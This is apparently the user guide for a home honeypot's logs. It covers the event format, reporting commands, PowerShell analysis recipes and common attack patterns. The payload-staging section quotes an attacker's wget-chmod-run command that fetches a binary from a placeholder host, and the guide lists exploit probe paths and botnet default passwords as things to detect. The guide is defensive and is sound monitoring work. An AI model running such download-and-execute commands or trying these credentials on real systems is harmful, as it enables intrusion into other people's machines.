# Sentinel-HP — Turning Logs Into Intelligence

## The data you have

Every event is one JSON line in `data/logs/events-YYYYMMDD.jsonl`:

```json
{
  "ts": "2026-12-01T14:23:07.841+06:00",
  "sensor": "sentinel-home",
  "svc": "telnet",
  "port": 23,
  "proto": "tcp",
  "src_ip": "193.42.33.17",
  "dst_ip": "192.168.0.128",
  "kind": "auth",
  "sev": 3,
  "sigs": ["telnet-bruteforce", "default-creds"],
  "user": "root",
  "secret": "a3f21c",
  "secret_mode": "hash",
  "summary": "login attempt root / ****",
  "bytes_in": 34,
  "conn_id": "c81f",
  "country": "RU",
  "tls": { "sni": null, "ja3": "e3a5…", "versions": ["TLS1.2"], "ciphers": 14 }
}
```

Event `kind` values you will see most:

| kind | what it means |
|---|---|
| `conn` | a TCP connection was accepted |
| `scan` | probe with no payload / unusual ordering |
| `auth` | credential attempt (SSH, Telnet, FTP, MySQL, SMTP, Redis `AUTH`) |
| `http_request` | full HTTP request, path + headers + query |
| `http_exploit` | matched a known exploit signature (CVE path, Log4Shell, etc.) |
| `command` | attacker typed something into the fake shell |
| `payload` | binary / upload / out-of-band URL captured (hash only) |
| `tls_hello` | ClientHello parsed → SNI + JA3 |
| `unidentified` | bytes that did not match the expected protocol |
| `throttled` | rate-limited and silently closed |
| `error` | internal error (should be rare) |

## Built-in reporting

```powershell
# what got hit in the last 24h
.\target\release\sentinel-hp.exe report --last 24h

# 7 days, CSV for Excel
.\target\release\sentinel-hp.exe report --last 7d --format csv > week.csv

# just the top attackers
.\target\release\sentinel-hp.exe report --last 24h --top 20
```

The dashboard (`http://127.0.0.1:8788/`) shows the same live: counts by service, top
source IPs, top signatures, severity over time, and a scrolling event feed. It exports
CSV from a button (no server-side code — the CSV is built in the browser).

## Questions this data answers well

**"Are people actually trying to get in, or is this just noise?"**
Look at `auth` events per service. Telnet/SSH with `root`/`admin`/`default` credentials
= commodity botnets (Mozi, Gafgyt, Mirai variants). Hundreds per day is normal for a
public IP.

**"What exploit kits are sweeping right now?"**
`http_exploit` with the `sigs` array tells you this directly. Common clusters:
- F5 BIG-IP, Log4Shell, Spring4Shell, GeoServer, ConCraft/MoveIt, vBulletin
- WordPress plugin paths (`/wp-content/plugins/…`) → automated, not targeted
- phpMyAdmin / `.env` / `wp-config.php.bak` → credential file harvesting
- `/vendor/phpunit/…`, `/\_ignition/execute-solution` → RCE attempts

**"Is anyone fingerprinting my specific box?"**
Filter for `unidentified` and raw ports. Targeted recon usually shows up as:
- unusual ports, low volume, one IP, repeated across days
- valid-looking SSH with unusual ciphers / JA3, non-standard username
- SMB/WinRM/RDP probes on the decoy ports

**"What tools are they using?"**
JA3 (`tls.ja3`) clusters by client library. Repeated JA3 across many IPs = one
malware family with distributed infrastructure. Repeated JA3 from one IP = one
operator changing IPs.

**"Where is it coming from?"**
`country` (offline table) + ASN ranges. Note: cloud/VPS providers dominate. Most
scanners come from compromised cheap VPS boxes, not residential ISPs.

## Patterns worth watching

### 1. The Mozi/Gafgyt telnet wave
Signature: `telnet`, user `root`, password from a short list (`root`, `1234`, `88888888`,
`vizxv`, `admin`), 10–40 attempts per IP per hour, mostly China/Vietnam/Brazil hosting.
Harmless to you, but it confirms the port-forward works.

### 2. SSH credential stuffing
Signature: `ssh` + `auth` events with the same username across many source IPs, or many
usernames from one IP. Common: `ubuntu`, `admin`, `test`, `oracle`, `postgres`, and
username==password.

### 3. Out-of-band payload staging
Signature: an HTTP request whose body or query contains `http://` or `ftp://` pointing at
someone else's server, or a telnet/SSH command like:
```
wget http://45.x.x.x/bins/arm7 ; chmod +x arm7 ; ./arm7
```
**Important**: the sensor records this text and the URL. It does **not** fetch it. That is
by design (`INV-NO-EGRESS`, `INV-NO-DROP`). The hash of any uploaded file is enough to look
up on VirusTotal from another machine.

### 4. Exploit probes with no follow-up
A one-off hit on `/wp-login.php`, `/.env`, `/phpmyadmin/` from a new IP is just a sweeper.
The interesting signal is a **repeat visitor** — same IP or same JA3 hitting a new path
each day. That's reconnaissance.

### 5. Scans that adapt
If you see the same source IP probing ports in an ordered way (22, 23, 80, 443, 3306, …)
and then changing behaviour after your fake responses, someone is interactively testing
your banner. Very rare in commodity malware, common in security-researchers and in
targeted actors.

## Simple analysis recipes

PowerShell, no extra tools:

```powershell
$log = "data\logs\events-$(Get-Date -Format yyyyMMdd).jsonl"
$e = Get-Content $log | ForEach-Object { $_ | ConvertFrom-Json }

# top 10 source IPs
$e | Group-Object src_ip | Sort-Object Count -Descending | Select-Object -First 10 Count, Name

# every distinct exploit signature seen
$e | Where-Object sigs | ForEach-Object { $_.sigs } | Sort-Object -Unique

# all usernames tried, with counts
$e | Where-Object user | Group-Object user | Sort-Object Count -Descending | Select-Object Count, Name

# count by service
$e | Group-Object svc | Sort-Object Count -Descending

# HTTP paths hit, most common first
$e | Where-Object kind -eq 'http_request' | Group-Object path |
     Sort-Object Count -Descending | Select-Object -First 30 Count, Name

# IPs that hit more than 3 different services (broader recon)
$e | Group-Object src_ip | Where-Object { ($_.Group | Select-Object svc -Unique).Count -gt 3 } |
     ForEach-Object { "{0} -> {1}" -f $_.Name, (($_.Group | Select-Object svc -Unique) -join ',') }
```

Python (if you want charts) — just read the JSONL with `pandas.read_json(lines=True)`.

## Sharing your data responsibly

The logs contain **other people's IP addresses**. That is personal data under GDPR and
similar laws. Before you post a screenshot or upload a CSV:
- Blur or hash the last octet of source IPs, or
- Share only aggregate counts, or
- Post only the signature names and JA3 hashes (those are not PII).

Never publish a log that contains `secret_mode: "plain"` entries.

## What this honeypot will NOT tell you

- Whether an exploit would have worked on your real services (it doesn't run them).
- What the malware does (it doesn't execute it).
- Who is behind an attack (IP attribution is weak; hosting is often stolen or rented).
- Anything about your actual network security — the sensor only sees traffic on its
  forwarded ports, on its own listeners, nothing else.

## Building on it

Good next steps, in rough order of value:

1. **Alerting** — a small script that tails the JSONL and pushes to ntfy/Pushover when a
   signature in a watchlist fires (e.g. any `http_exploit` with severity >= 4).
2. **Enrichment** — a separate, *network-enabled* post-processing script (never part of
   the sensor binary) that looks up ASNs and abuse feeds and writes a sidecar JSONL. Keep
   the boundary clean: sensor = no egress; enricher = no attacker input execution.
3. **Retention** — a monthly job that gzips old day-files and keeps them off the C: drive.
4. **Multiple sensors** — run one at home and one on a $4 VPS with no route to anything, and
   diff the results. The VPS sees far more targeted traffic than a residential IP.
5. **Custom bait** — add your own fake pages, tokens, or a canary file hash to
   `src/protos/raw.rs`'s decoy responder. Any hit on a unique token = someone is reading
   your logs or your network.
